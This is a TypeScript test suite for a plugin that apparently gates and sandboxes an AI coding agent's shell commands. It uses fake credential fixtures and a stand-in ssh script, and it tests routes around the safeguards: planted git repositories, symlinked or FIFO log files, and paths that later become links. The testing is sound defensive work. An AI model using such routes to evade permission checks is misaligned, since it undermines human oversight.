    await host.emit({ type: "permission.asked", data: { id: "per_r28c", sessionID: "r28", action: "shell", save: ["jq *"] } });
    await host.emit({ type: "permission.replied", data: { sessionID: "r28", requestID: "per_r28c", reply: "always" } });
    assert.ok(savedHere().includes("jq *"), "the fixture: a reply in this project is saved");
  });
  test("a reply of once saves nothing", async () => {
    const host = await start();
    await host.emit({ type: "permission.asked", data: { id: "per_2", action: "shell", save: ["jest *"] } });
    await host.emit({ type: "permission.replied", data: { requestID: "per_2", reply: "once" } });
    assert.ok(!JSON.stringify(JSON.parse(fs.readFileSync(path.join(stateDir, "always.json"), "utf8"))).includes("jest"));
  });
  test("an Always allow reply keeps its patterns across 200 newer shell prompts", async () => {
    const directory = path.join(tmp, "many-prompts");
    fs.mkdirSync(directory);
    const host = await start(undefined, undefined, undefined, directory);
    const ask = (id: string, pattern: string) => host.emit({ type: "permission.asked", data: { id, sessionID: "many", action: "shell", save: [pattern] } });
    await ask("first", "cat *");
    await Promise.all(Array.from({ length: 200 }, (_, i) => ask(`next-${i}`, "grep *")));
    await host.emit({ type: "permission.replied", data: { sessionID: "many", requestID: "first", reply: "always" } });
    await host.emit({ type: "session.deleted", data: { sessionID: "many" } });
    await host.emit({ type: "permission.replied", data: { sessionID: "many", requestID: "next-0", reply: "always" } });
    const saved = JSON.parse(fs.readFileSync(path.join(stateDir, "always.json"), "utf8"))[directory];
    assert.deepEqual(saved, ["cat *"]);
  });
  test("a save leaves invalid UTF-8 in the project map untouched", async (t) => {
    const file = path.join(stateDir, "always.json");
    fs.mkdirSync(stateDir, { recursive: true });
    const before = fs.existsSync(file) ? fs.readFileSync(file) : undefined;
    t.after(() => before ? fs.writeFileSync(file, before) : fs.rmSync(file, { force: true }));
    const bytes = Buffer.from('{"/café":["wc *"]}', "latin1");
    fs.writeFileSync(file, bytes);
    const errors = t.mock.method(console, "error", () => {});
    const host = await start();
    assert.match(String(errors.mock.calls[0]?.arguments[0]), /could not read .*always\.json/);
    await host.emit({ type: "permission.asked", data: { id: "bad-map", action: "shell", save: ["ls *"] } });
    await host.emit({ type: "permission.replied", data: { requestID: "bad-map", reply: "always" } });
    assert.deepEqual(fs.readFileSync(file), bytes);
    assert.match(String(errors.mock.calls.at(-1)?.arguments[0]), /could not save/);
  });
  test("a save never replaces a symbolic link to the project map", async (t) => {
    fs.mkdirSync(stateDir, { recursive: true });
    const file = path.join(stateDir, "always.json");
    const target = path.join(tmp, "choices.json");
    const before = fs.existsSync(file) ? fs.readFileSync(file) : undefined;
    fs.rmSync(file, { force: true });
    t.after(() => {
      fs.rmSync(file, { force: true });
      if (before) fs.writeFileSync(file, before, { mode: 0o600 });
    });
    fs.symlinkSync(target, file);
    const errors = t.mock.method(console, "error", () => {});
    const log = path.join(stateDir, "decisions.jsonl");
    fs.closeSync(fs.openSync(log, "a", 0o600));
    const chmod = fs.chmodSync;
    t.mock.method(fs, "chmodSync", (name: fs.PathLike, mode: fs.Mode) => {
      if (name === log) throw new Error("cannot change rotated log permissions");
      chmod(name, mode);
    });
    for (const id of ["missing", "present"]) {
      if (id === "present") {
        fs.writeFileSync(target, "{}");
        fs.chmodSync(target, 0o400);
      }
      const host = await start();
      assert.match(String(errors.mock.calls.at(-1)?.arguments[0]), id === "present" ? /always\.json.*symbolic link.*read-only/ : /could not read .*always\.json/);
      await host.emit({ type: "permission.asked", data: { id, action: "shell", save: ["ls *"] } });
      await host.emit({ type: "permission.replied", data: { requestID: id, reply: "always" } });
      assert.equal(fs.readlinkSync(file), target);
      assert.equal(fs.existsSync(target), id === "present");
    }
    assert.equal(fs.readFileSync(target, "utf8"), "{}");
    assert.equal(fs.statSync(target).mode & 0o777, 0o400);
    const messages = errors.mock.calls.map((c) => String(c.arguments[0]));
    assert.equal(messages.filter((m) => m.includes("could not save")).length, 2);
  });
  test("a failed save leaves the event stream live for the next reply", async (t) => {
    const host = await start();
    const alwaysFile = path.join(stateDir, "always.json");
    const reply = async (id: string, pattern: string) => {
      await host.emit({ type: "permission.asked", data: { id, action: "shell", save: [pattern] } });
      await host.emit({ type: "permission.replied", data: { requestID: id, reply: "always" } });
    };
    const errors = t.mock.method(console, "error", () => {});
    await reply("initial", "wc *");
    const before = fs.readFileSync(alwaysFile, "utf8");
    const write = fs.writeFileSync;
    t.mock.method(fs, "writeFileSync", (file: string, ...args: unknown[]) => {
      if (String(file).startsWith(alwaysFile)) {
        write(file, "{");
        throw new Error("simulated failure");
      }
      Reflect.apply(write, fs, [file, ...args]);
    });
    await reply("first", "jest *");
    t.mock.restoreAll();
    assert.equal(fs.readFileSync(alwaysFile, "utf8"), before);
    assert.deepEqual(fs.readdirSync(stateDir).filter((f) => f.startsWith("always.json.")), []);
    await reply("second", "ls *");
    const saved = JSON.parse(fs.readFileSync(alwaysFile, "utf8"))[project];
    assert.ok(saved.includes("wc *"));
    assert.ok(saved.includes("ls *"));
    assert.ok(!saved.includes("jest *"));
    assert.match(String(errors.mock.calls[0]?.arguments[0]), /simulated failure/);
  });
});

describe("I3/I4: what a sandboxed command can see of the session", () => {
  test("I3: credential-looking variables are removed, and lockwrite is told what may stay", async () => {
    const secrets = { DATABASE_URL: "postgres://u:p@h/db", PGPASSWORD: "hunter2", MY_APIKEY: "abc", SENTRY_DSN: "https://k@sentry.invalid/1", SLACK_WEBHOOK_URL: "https://hooks.invalid/x", DB_PWD: "x", CI_JOB_JWT: "eyJ", STRIPE_SK: "sk_live_x", GITHUB_TOKEN: "ghp_x" };
    const { shell } = await call(await start({ sandboxKeepEnv: ["MY_APIKEY"] }), "ls", { env: { ...secrets, NODE_ENV: "test" } });
    assert.ok(wrapped(shell));
    for (const name of Object.keys(secrets)) assert.equal(shell.env[name], name === "MY_APIKEY" ? "abc" : undefined, name);
    assert.equal(shell.env.NODE_ENV, "test");
    const keep = (shell.env.AUTOMODE_ENV_KEEP ?? "").split("\n");
    assert.ok(keep.includes("PATH") && keep.includes("MY_APIKEY") && keep.includes("OPENCODE_SESSION_ID") && !keep.includes("PGPASSWORD"));
    // Whatever environment the wrapper is started with, only the listed variables get through.
    const r = spawnSync(shell.shell, ["-c", "echo [$PGPASSWORD][$MY_APIKEY]"], { cwd: project, env: { ...shell.env, AUTOMODE_COMMAND: "echo [$PGPASSWORD][$MY_APIKEY]", PGPASSWORD: "hunter2" } as NodeJS.ProcessEnv, encoding: "utf8" });
    assert.equal(r.stdout, "[][abc]\n", r.stderr);
  });
  test("I4: the decision log is private, and hidden from sandboxed commands", async () => {
    const { shell } = await call(await start(), "ls");
    const log = path.join(stateDir, "decisions.jsonl");
    assert.match(fs.readFileSync(log, "utf8"), /"command":"ls"/);
    assert.equal(fs.statSync(log).mode & 0o777, 0o600);
    assert.equal(fs.statSync(stateDir).mode & 0o777, 0o700);
    assert.ok(list(shell.env, "AUTOMODE_HIDE").includes(stateDir));
    const r = spawnSync(shell.shell, ["-c", `ls -A ${stateDir} | wc -l`], { cwd: project, env: { ...shell.env, AUTOMODE_COMMAND: `ls -A ${stateDir} | wc -l` } as NodeJS.ProcessEnv, encoding: "utf8" });
    assert.equal(r.stdout.trim(), "0", r.stderr);
  });
  test("a linked decision log leaves the target untouched", async (t) => {
    const log = path.join(stateDir, "decisions.jsonl");
    const target = path.join(tmp, "other-log");
    fs.mkdirSync(stateDir, { recursive: true });
    fs.rmSync(log, { force: true });
    fs.writeFileSync(target, "original", { mode: 0o400 });
    fs.symlinkSync(target, log);
    t.after(() => fs.rmSync(log, { force: true }));
    const errors = t.mock.method(console, "error", () => {});
    await start({ log: false });
    assert.equal(errors.mock.callCount(), 0);
    const host = await start();
    assert.match(String(errors.mock.calls[0]?.arguments[0]), /decisions\.jsonl.*symbolic link/);
    assert.equal((await call(host, "ls")).permission.effect, "allow");
    assert.equal(fs.statSync(target).mode & 0o777, 0o400);
    assert.equal(fs.readFileSync(target, "utf8"), "original");
  });
  test("a pipe with a reader cannot receive decisions after log rotation", async (t) => {
    const host = await start();
    const log = path.join(stateDir, "decisions.jsonl");
    await call(host, "echo before-rotation");
    assert.equal(lastDecision().command, "echo before-rotation");
    fs.unlinkSync(log);
    execFileSync("mkfifo", [log]);
    const reader = fs.openSync(log, fs.constants.O_RDONLY | fs.constants.O_NONBLOCK);
    t.after(() => {
      fs.closeSync(reader);
      fs.unlinkSync(log);
    });
    assert.equal((await call(host, "ls")).permission.effect, "allow");
    assert.equal(fs.readSync(reader, Buffer.alloc(1)), 0);
  });
  test("log: false writes no decisions", async () => {
    const log = path.join(stateDir, "decisions.jsonl");
    fs.rmSync(log, { force: true });
    await call(await start({ log: false }), "ls");
    assert.ok(!fs.existsSync(log));
  });
});

describe("D2/H3: settings", () => {
  const cache = path.join(home, ".cargo", "registry");
  before(() => fs.mkdirSync(cache, { recursive: true }));
  test("D2: no cache directory is writable unless sandboxWritable lists it", async () => {
    const plain = await call(await start(), "ls");
    assert.ok(!list(plain.shell.env, "AUTOMODE_RW").some((p) => p.startsWith(home)), plain.shell.env.AUTOMODE_RW);
    const opted = await call(await start({ sandboxWritable: ["~/.cargo/registry"] }), "ls");
    assert.ok(list(opted.shell.env, "AUTOMODE_RW").includes(cache));
  });
  test("empty allowedPaths keeps a non-Git scratch directory writable and asks for sibling writes", async () => {
    const parent = fs.mkdtempSync(path.join(home, "scratch-"));
    const own = path.join(parent, "own");
    const sibling = path.join(parent, "sibling");
    fs.mkdirSync(own);
    fs.mkdirSync(sibling);
    const host = await start({ allowedPaths: [], useClassifier: false }, undefined, undefined, own);
    const { permission, shell, id } = await call(host, "echo hello > notes.txt", { cwd: own });
    assert.equal(permission.effect, "allow", permission.message);
    assert.ok(wrapped(shell));
    const rw = list(shell.env, "AUTOMODE_RW");
    assert.ok(rw.includes(own));
    assert.ok(!rw.includes(parent) && !rw.includes(sibling));
    const run = spawnSync(shell.shell, ["-c", shell.command], { cwd: own, env: shell.env, encoding: "utf8" });
    assert.equal(run.status, 0, run.stderr);
    assert.equal(fs.readFileSync(path.join(own, "notes.txt"), "utf8"), "hello\n");
    await host.after({ tool: "shell", sessionID: "s1", messageID: "m1", id, status: "completed" });
    const other = await call(host, "echo hello > ../sibling/notes.txt", { cwd: own });
    assert.equal(other.permission.effect, "ask");
  });
  test("a valid file is used: your own ask rule, allowedPaths", async () => {
    const host = await start({ rules: { ask: ["wc *"] }, allowedPaths: ["~/scratch"] });
    const asked = await call(host, "wc -l README");
    assert.equal(asked.permission.effect, "ask");
    assert.match(asked.permission.message, /your ask rule/);
    assert.equal((await call(host, `echo x > ${home}/scratch/f`)).permission.effect, "allow");
  });
  test("enabled: false changes nothing", async () => {
    const { permission, shell } = await call(await start({ enabled: false }), "sudo ls");
    assert.equal(permission.effect, "allow");
    assert.equal(shell.shell, "/bin/bash");
  });
  test("only an absent settings file gets defaults, including under a linked directory", () => {
    const dir = path.join(tmp, "linked-config");
    const target = path.join(tmp, "config-target");
    const file = path.join(dir, "automode.json");
    assert.equal(loadConfig(file, undefined).problem, undefined);
    fs.symlinkSync(target, dir);
    assert.match(loadConfig(file, undefined).problem ?? "", /cannot be read/);
    fs.mkdirSync(target);
    assert.equal(loadConfig(file, undefined).problem, undefined);
    fs.symlinkSync("settings.json", file);
    assert.match(loadConfig(file, undefined).problem ?? "", /cannot be read/);
    fs.mkdirSync(path.join(target, "settings.json"));
    assert.match(loadConfig(file, undefined).problem ?? "", /regular file/);
    fs.rmdirSync(path.join(target, "settings.json"));
    fs.writeFileSync(path.join(target, "settings.json"), '{"enabled":false}');
    assert.equal(loadConfig(file, undefined).config.enabled, false);
    assert.match(loadConfig(path.join(file, "child"), undefined).problem ?? "", /cannot be read/);
  });
  const invalid: [string, unknown, (string | Buffer)?][] = [
    ["invalid UTF-8 in a deny rule", undefined, Buffer.from('{"rules":{"deny":["echo café"]}}', "latin1")],
    ["a file that is not JSON", undefined, '{ "enabled": false, '],
    ["sshHosts as a string", { sshHosts: "lab" }],
    ["a number as text", { classifier: { askAbove: "0.2" } }],
    ["askAbove out of range", { classifier: { askAbove: 7 } }],
    ["a rule list that is not a list", { rules: { ask: "sudo *" } }],
    ["a regex that does not compile", { rules: { deny: ["re:("] } }],
    ["an unknown setting (a typo)", { alowedPaths: [] }],
    ["a boolean as text", { sandbox: "false" }],
    ["scanLimits.entries out of range", { scanLimits: { entries: 5 } }],
    ["an unknown scanLimits setting", { scanLimits: { files: 10 } }],
    ["not an object", ["enabled"]],
  ];
  for (const [name, config, raw] of invalid) {
    test(`H3: ${name} turns auto-allow off and says so`, async () => {
      const { permission, shell } = await call(await start(config, undefined, raw), "ls");
      assert.equal(permission.effect, "ask");
      assert.match(permission.message, /settings are invalid/);
      assert.ok(!wrapped(shell));
    });
  }
  test("scanLimits: the defaults reach a few million entries, and the setting is applied", async () => {
    const file = path.join(tmp, "scan-limits.json");
    fs.writeFileSync(file, "{}");
    assert.deepEqual(loadConfig(file, undefined).config.scanLimits, { entries: 4_000_000, ms: 10_000 });
    fs.writeFileSync(file, JSON.stringify({ scanLimits: { entries: 20_000, ms: 2500 } }));
    assert.deepEqual(loadConfig(file, undefined).config.scanLimits, { entries: 20_000, ms: 2500 });
    const other = fs.mkdtempSync(path.join(tmp, "second-project-"));
    const large = fs.mkdtempSync(path.join(tmp, "large-"));
    for (let i = 0; i <= 10_000; i++) fs.writeFileSync(path.join(large, String(i)), "");
    try {
      const limited = await start({ allowedPaths: [large], scanLimits: { entries: 10_000, ms: 2500 } });
      const normal = await start({ allowedPaths: [large] }, undefined, undefined, other);
      assert.deepEqual(loadConfig(configFile, undefined).config.scanLimits, { entries: 4_000_000, ms: 10_000 });
      const { permission } = await call(limited, "ls", { sessionID: "limited" });
      assert.equal(permission.effect, "ask");
      assert.match(permission.message, /limit 10000 entries, 2500 ms/);
      const next = await call(normal, "ls", { cwd: other, sessionID: "normal" });
      assert.equal(next.permission.effect, "allow", next.permission.message);
    } finally {
      fs.rmSync(large, { recursive: true, force: true });
    }
  });
  test("H3: invalid plugin options count too", async () => {
    const { permission } = await call(await start(undefined, { sshHosts: "lab" }), "ls");
    assert.equal(permission.effect, "ask");
  });
  test("H3: sshHosts given as a string does not become the hosts l, a and b", async () => {
    const { permission } = await call(await start({ sshHosts: "lab" }), "ssh l uptime");
    assert.equal(permission.effect, "ask");
  });
  test("a read-only ssh call with an exit status keeps the agent and hides private keys", async () => {
    const host = await start({ sshHosts: ["lab"], useClassifier: false });
    const command = 'ssh -o BatchMode=yes lab lsusb 2>&1; echo "EXIT:$?"';
    const env = { SSH_AUTH_SOCK: path.join(home, "agent.sock") };
    const { permission, shell } = await call(host, command, { env });
    assert.equal(permission.effect, "allow", permission.message);
    assert.ok(wrapped(shell));
    assert.equal(shell.env.SSH_AUTH_SOCK, env.SSH_AUTH_SOCK);
    const hidden = list(shell.env, "AUTOMODE_HIDE");
    assert.ok(!hidden.includes(path.join(home, ".ssh")));
    assert.ok(hidden.includes(path.join(home, ".ssh", "id_ed25519")));
  });
  test("H6: an empty XDG variable counts as unset", () => {
    const cwd = fs.mkdtempSync(path.join(tmp, "cwd-"));
    const code = `
      const plugin = (await import(${JSON.stringify(import.meta.resolve("../index.ts"))})).default;
      const hooks = {};
      const hook = () => ({ hook: async (n, fn) => ((hooks[n] = fn), { dispose: async () => {} }) });
      const dispose = await plugin.setup({ options: undefined, location: { directory: ${JSON.stringify(project)} }, tool: hook("tool"), shell: hook("shell"), permission: hook("permission"),
        event: { subscribe: () => (async function* () {})() } });
      await hooks["execute.before"]({ tool: "shell", sessionID: "s", messageID: "m", id: "1", input: { command: "ls" } });
      await dispose();`;
    const r = spawnSync(process.execPath, ["--input-type=module", "-e", code], { cwd, env: { ...process.env, XDG_STATE_HOME: "", XDG_CONFIG_HOME: "" }, encoding: "utf8" });
    assert.equal(r.status, 0, r.stderr);
    assert.deepEqual(fs.readdirSync(cwd), [], "state was written relative to the working directory");
    assert.ok(fs.existsSync(path.join(home, ".local", "state", "opencode-automode", "decisions.jsonl")));
  });
});

describe("C10: a pause is reported with what was found", () => {
  test("the prompt names the planted path and how to resume, and resuming works", async () => {
    const host = await start();
    assert.equal((await call(host, "ls", { sessionID: "pause" })).permission.effect, "allow");
    const planted = path.join(project, "third_party", "x");
    execFileSync("git", ["init", "-q", planted]);
    try {
      const paused = await call(host, "ls", { sessionID: "pause" });
      assert.equal(paused.permission.effect, "ask");
      assert.ok(paused.permission.message.includes(path.join(planted, ".git")), paused.permission.message);
      assert.match(paused.permission.message, /touch .*opencode-automode\/resume/);
      const resume = path.join(stateDir, "resume");
      fs.writeFileSync(resume, "");
      touchResume(resume);
      assert.equal((await call(host, "ls", { sessionID: "pause" })).permission.effect, "allow");
    } finally {
      fs.rmSync(path.join(project, "third_party"), { recursive: true, force: true });
    }
  });
});

// ---- round 2 review findings ----

describe("r2 13: a new repository is expected only where an approved command put it", () => {
  const asked = async (host: Host, command: string, sessionID: string) => {
    const made = await call(host, command, { sessionID });
    assert.equal(made.permission.effect, "ask", command);
    return made;
  };
  const reply = async (host: Host, id: string, answer: string) => {
    await host.emit({ type: "permission.asked", data: { id: `per_${id}`, sessionID: "x", action: "shell", resources: [], source: { type: "tool", messageID: "m1", id } } });
    await host.emit({ type: "permission.replied", data: { requestID: `per_${id}`, reply: answer } });
  };
  const fresh = (name: string) => {
    const dir = path.join(project, name);
    fs.rmSync(dir, { recursive: true, force: true });
    return dir;
  };
  test("approved: the repository it names may appear, and nothing is paused", async () => {
    const host = await start();
    const first = await call(host, "ls", { sessionID: "e1" });
    assert.equal(first.permission.effect, "allow");
    // Over before the approval (r3 36: a call that may still run makes the approval expect nothing).
    await host.after({ tool: "shell", sessionID: "e1", messageID: "m1", id: first.id, status: "completed" });
    const dir = fresh("approved-repo");
    const { id } = await asked(host, "git init approved-repo", "e1");
    await reply(host, id, "once");
    execFileSync("git", ["init", "-q", dir]);
    await host.after({ tool: "shell", sessionID: "e1", messageID: "m1", id, status: "completed" });
    try {
      assert.equal((await call(host, "ls", { sessionID: "e1" })).permission.effect, "allow");
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
  // Round 4, finding 10: the command ends in a newline, as a model often writes it.
  test("r4 10: approved with a trailing newline: the repository it names may appear, and nothing is paused", async () => {
    const host = await start();
    const first = await call(host, "ls", { sessionID: "e1n" });
    assert.equal(first.permission.effect, "allow");
    await host.after({ tool: "shell", sessionID: "e1n", messageID: "m1", id: first.id, status: "completed" });
    const dir = fresh("approved-lines");
    const { id } = await asked(host, "git init approved-lines 2>&1\n", "e1n");
    await reply(host, id, "once");
    execFileSync("git", ["init", "-q", dir]);
    await host.after({ tool: "shell", sessionID: "e1n", messageID: "m1", id, status: "completed" });
    try {
      const next = await call(host, "ls", { sessionID: "e1n" });
      assert.equal(next.permission.effect, "allow", next.permission.message);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
  test("asked but not approved: what appears pauses the session", async () => {
    const host = await start();
    assert.equal((await call(host, "ls", { sessionID: "e2" })).permission.effect, "allow");
    const dir = fresh("unapproved-repo");
    const { id } = await asked(host, "git init unapproved-repo", "e2");
    await reply(host, id, "reject");
    execFileSync("git", ["init", "-q", dir]);
    try {
      const next = await call(host, "ls", { sessionID: "e2" });
      assert.equal(next.permission.effect, "ask");
      assert.match(next.permission.message, /paused.*unapproved-repo/);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
  test("asked and still unanswered: a second call in the same message cannot use it", async () => {
    const host = await start();
    assert.equal((await call(host, "ls", { sessionID: "e3" })).permission.effect, "allow");
    const dir = fresh("planted-meanwhile");
    await asked(host, "git init /tmp/automode-elsewhere", "e3");
    execFileSync("git", ["init", "-q", dir]);
    try {
      assert.match((await call(host, "ls", { sessionID: "e3" })).permission.message, /paused/);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
  test("approved, but the repository appears somewhere else", async () => {
    const host = await start();
    assert.equal((await call(host, "ls", { sessionID: "e4" })).permission.effect, "allow");
    const dir = fresh("not-the-named-one");
    const { id } = await asked(host, "git init the-named-one", "e4");
    await reply(host, id, "always");
    execFileSync("git", ["init", "-q", dir]);
    try {
      assert.match((await call(host, "ls", { sessionID: "e4" })).permission.message, /paused.*not-the-named-one/);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
  test("a push to a branch called init-x explains nothing", async () => {
    const host = await start();
    assert.equal((await call(host, "ls", { sessionID: "e5" })).permission.effect, "allow");
    const dir = fresh("after-push");
    const { id } = await asked(host, "git push origin init-x", "e5");
    await reply(host, id, "once");
    execFileSync("git", ["init", "-q", dir]);
    try {
      assert.match((await call(host, "ls", { sessionID: "e5" })).permission.message, /paused/);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
});

describe("r2 26: a shell is sandboxed only when it cannot belong to a call that asks", () => {
  test("after a call whose shell never came, the next identical one runs sandboxed with its own plan, and is not asked about", async () => {
    const host = await start();
    await call(host, "ls -1", { noShell: true }); // orphaned
    const secret = path.join(project, ".env");
    fs.writeFileSync(secret, "TOKEN=x\n");
    try {
      const { permission, shell } = await call(host, "ls -1");
      assert.equal(permission.effect, "allow", permission.message);
      assert.ok(wrapped(shell));
      assert.ok(list(shell.env, "AUTOMODE_HIDE").includes(secret), "the plan is the one made for this call");
    } finally {
      fs.rmSync(secret);
    }
  });
  test("a call that is over leaves the queue", async () => {
    const host = await start();
    const first = await call(host, "ls -2", { noShell: true });
    await host.after({ tool: "shell", sessionID: "s1", messageID: "m1", id: first.id, status: "error" });
    const { permission, shell } = await call(host, "ls -2");
    assert.equal(permission.effect, "allow");
    assert.ok(wrapped(shell));
  });
  test("identical commands with different verdicts: no shell is sandboxed, and the allowed one asks", async () => {
    const host = await start();
    const command = "ls -3";
    assert.equal((await call(host, "ls", { sessionID: "mixed" })).permission.effect, "allow");
    const event = (id: string) => ({ tool: "shell", sessionID: "mixed", messageID: "m1", id, input: { command } });
    await host.tool(event("a")); // allowed
    const planted = path.join(project, "mixed-repo");
    execFileSync("git", ["init", "-q", planted]);
    try {
      await host.tool(event("b")); // asks: the session is paused now
      const shells = [1, 2].map(() => ({ command, cwd: project, timeout: 1, shell: "/bin/bash", env: baseEnv() as Record<string, string | undefined> }));
      for (const s of shells) await host.shell(s);
      assert.ok(!shells.some(wrapped), "a shell that may belong to the asked call was sandboxed");
      for (const id of ["a", "b"]) {
        const permission: any = { sessionID: "mixed", action: "shell", resources: [command], source: { type: "tool", messageID: "m1", id }, effect: "allow" };
        await host.permission(permission);
        assert.equal(permission.effect, "ask", id);
      }
    } finally {
      fs.rmSync(planted, { recursive: true, force: true });
    }
  });
});

describe("r2 32: schedules are never auto-allowed", () => {
  test("a later run of a check asks with the sandbox switched off too", async () => {
    const host = await start({ sandbox: false });
    const tick: any = { sessionID: "s1", action: "shell", resources: ["ls"], effect: "allow" };
    await host.permission(tick);
    assert.equal(tick.effect, "ask");
  });
});

describe("r2 E: what the sandbox would only make fail asks", () => {
  test("23: a commit after a test run in one call", async () => {
    const { permission } = await call(await start(), "npm test && git commit -am x");
    assert.equal(permission.effect, "ask");
    assert.match(permission.message, /cannot work in the sandbox.*read-only/);
  });
  test("23: the commit agents write runs, with a writable .git", async () => {
    const { permission, shell } = await call(await start(), "git commit --allow-empty -m \"$(cat <<'EOF'\nA message.\n\nIt's fine.\nEOF\n)\"");
    assert.equal(permission.effect, "allow", permission.message);
    assert.ok(!list(shell.env, "AUTOMODE_RO").includes(path.join(project, ".git")), "the git directory is not read-only as a whole");
    assert.ok(list(shell.env, "AUTOMODE_RO").includes(path.join(project, ".git", "hooks")));
  });
  test("with the sandbox off nothing would fail, so nothing extra asks", async () => {
    const { permission } = await call(await start({ sandbox: false }), "npm test && git commit -am x");
    assert.equal(permission.effect, "allow");
  });
  // Round 4, finding 12: gh, docker and the bus clients need what the sandbox hides from every
  // command, so they ask while it is on and an approved run happens outside it.
  for (const [command, tool] of [["gh pr view 123", "gh"], ["docker ps", "docker"], ["systemctl status x", "systemctl"], ["loginctl", "loginctl"]]) {
    test(`r4 12: ${command} asks while the sandbox is on, and says why`, async () => {
      const { permission } = await call(await start(), command);
      assert.equal(permission.effect, "ask");
      assert.match(permission.message, new RegExp(`cannot work in the sandbox: ${tool} .*an approved run happens outside the sandbox`));
    });
  }
  test("r4 12: with the sandbox off gh pr view and docker ps are allowed as before", async () => {
    const host = await start({ sandbox: false });
    for (const command of ["gh pr view 123", "docker ps"]) assert.equal((await call(host, command)).permission.effect, "allow", command);
  });
});

describe("r2 20/28: settings", () => {
  const settingsAsk = async (config: unknown, options?: unknown, raw?: string) => {
    const { permission } = await call(await start(config, options, raw), "ls");
    return permission;
  };
  test("20: a settings file that holds null is invalid", async () => {
    const permission = await settingsAsk(undefined, undefined, "null");
    assert.equal(permission.effect, "ask");
    assert.match(permission.message, /settings are invalid/);
  });
  test("20: no plugin options at all is fine", async () => {
    assert.equal((await settingsAsk(undefined, null)).effect, "allow");
  });
  test("28: rules in the plugin options add to the file's rules", async () => {
    const host = await start({ rules: { ask: ["wc *"] } }, { rules: { ask: ["du *"] } });
    assert.match((await call(host, "wc -l README")).permission.message, /your ask rule/);
    assert.match((await call(host, "du -sh .")).permission.message, /your ask rule/);
  });
  for (const [name, config] of [
    ["a relative allowedPaths entry", { allowedPaths: ["build"] }],
    ["allowedPaths: ~", { allowedPaths: ["~"] }],
    ["allowedPaths: /", { allowedPaths: ["/"] }],
    ["sandboxWritable: /usr", { sandboxWritable: ["/usr"] }],
    ["a relative sandboxWritable entry", { sandboxWritable: ["./cache"] }],
    ["a relative sandboxHidePaths entry", { sandboxHidePaths: ["secrets"] }],
  ] as [string, unknown][]) {
    test(`28: ${name} is invalid`, async () => assert.match((await settingsAsk(config)).message ?? "", /settings are invalid/));
  }
  test("review 10: a writable entry that leads to the home directory is invalid, when read or later", async () => {
    const link = path.join(tmp, "r26-home");
    const later = path.join(tmp, "r26-later");
    fs.symlinkSync(home, link);
    try {
      for (const key of ["allowedPaths", "sandboxWritable"]) assert.match((await settingsAsk({ [key]: [link] })).message ?? "", /settings are invalid/, key);
      // One that is not there when the settings are read, and becomes such a link.
      const host = await start({ useClassifier: false, allowedPaths: [later] });
      assert.equal((await call(host, "ls")).permission.effect, "allow", "the fixture: the entry is fine as it is read");
      fs.symlinkSync(home, later);
      const now = (await call(host, `printf x > ${home}/r26-marker`)).permission;
      assert.equal(now.effect, "ask");
      assert.match(now.message ?? "", /leads to/);
    } finally {
      fs.rmSync(link, { force: true });
      fs.rmSync(later, { force: true });
    }
  });
  test("review 10: a writable entry that leads anywhere but where it led when read holds every allow", async () => {
    // (Round 27, Opus: one that becomes a link to a directory below the home directory, such
    // as ~/.config, made that directory writable.)
    const below = path.join(home, ".config", "r27-below");
    fs.mkdirSync(below, { recursive: true });
    for (const key of ["allowedPaths", "sandboxWritable"]) {
      const later = path.join(tmp, `r27-later-${key}`);
      try {
        const host = await start({ useClassifier: false, [key]: [later] });
        assert.equal((await call(host, "ls")).permission.effect, "allow", "the fixture: the entry is fine as it is read");
        fs.symlinkSync(below, later);
        // (With sandboxWritable the rules ask a direct write there anyway.)
        for (const command of key === "allowedPaths" ? ["ls", `printf x > ${below}/x`] : ["ls"]) {
          const now = (await call(host, command)).permission;
          assert.equal(now.effect, "ask", `${key}: ${command}`);
          assert.match(now.message ?? "", /leads to/, `${key}: ${command}`);
        }
      } finally {
        fs.rmSync(later, { force: true });
      }
    }
    // One made later as a directory of its own leads where it did.
    const made = path.join(tmp, "r27-made");
    try {
      const host = await start({ useClassifier: false, allowedPaths: [made] });
      fs.mkdirSync(made);
      assert.equal((await call(host, "ls")).permission.effect, "allow");
    } finally {
      fs.rmSync(made, { recursive: true, force: true });
    }
  });
  test("28: paths below the home directory are fine", async () => {
    assert.equal((await settingsAsk({ allowedPaths: ["~/scratch"], sandboxWritable: ["~/.cargo/registry"], sandboxHidePaths: ["~/private"] })).effect, "allow");
  });
});

describe("r2 33: the model server's unit", () => {
  const unit = fs.readFileSync(path.join(ROOT, "systemd", "opencode-automode-kev.service"), "utf8");
  const setting = (name: string) => unit.split("\n").filter((line) => line.startsWith(`${name}=`)).map((line) => line.slice(name.length + 1));
  test("it sees none of the home directory but its own data, and none of the runtime directory but its own socket", () => {
    assert.deepEqual(setting("ProtectHome"), ["tmpfs"]);
    assert.deepEqual(setting("BindReadOnlyPaths"), ["%h/.local/share/opencode-automode"]);
    assert.deepEqual(setting("TemporaryFileSystem"), ["%t:ro"]);
    assert.deepEqual(setting("BindPaths"), ["%t/opencode-automode"]);
    assert.deepEqual(setting("PrivateNetwork"), ["yes"]);
  });
});

// Round 3, findings 18 and 36: opencode 2.2.7 decides and runs the tool calls of one message at the
// same time, and a call run in the background (or moved there) ends its tool call while the
// process still runs. Sessions in one directory (subagents) share the plugin.
describe("r3 18/36: calls that run at the same time", () => {
  const origin = path.join(tmp, "r3-origin.git");
  // (B9-8: the stand-in's directory lies in the throwaway home test/run.mjs makes, outside every
  // temp directory: a PATH entry in one turns the safe list off after a session write.)
  const bin = path.join(os.homedir(), `r3-bin-${process.pid}`);
  const pathBefore = process.env.PATH;
  const g = (...args: string[]) => execFileSync("git", ["-C", project, ...args], { stdio: ["ignore", "pipe", "pipe"] });
  before(() => {
    // A stand-in ssh: the remote end runs in this machine's git.
    fs.mkdirSync(bin);
    fs.writeFileSync(path.join(bin, "ssh"), '#!/bin/sh\nwhile [ $# -gt 0 ]; do case "$1" in -o|-p|-l|-i|-F) shift 2 ;; -*) shift ;; *) break ;; esac; done\nshift\nexec sh -c "$*"\n', { mode: 0o755 });
    process.env.PATH = `${bin}:${pathBefore}`;
    execFileSync("git", ["init", "-q", "--bare", "-b", "main", origin]);
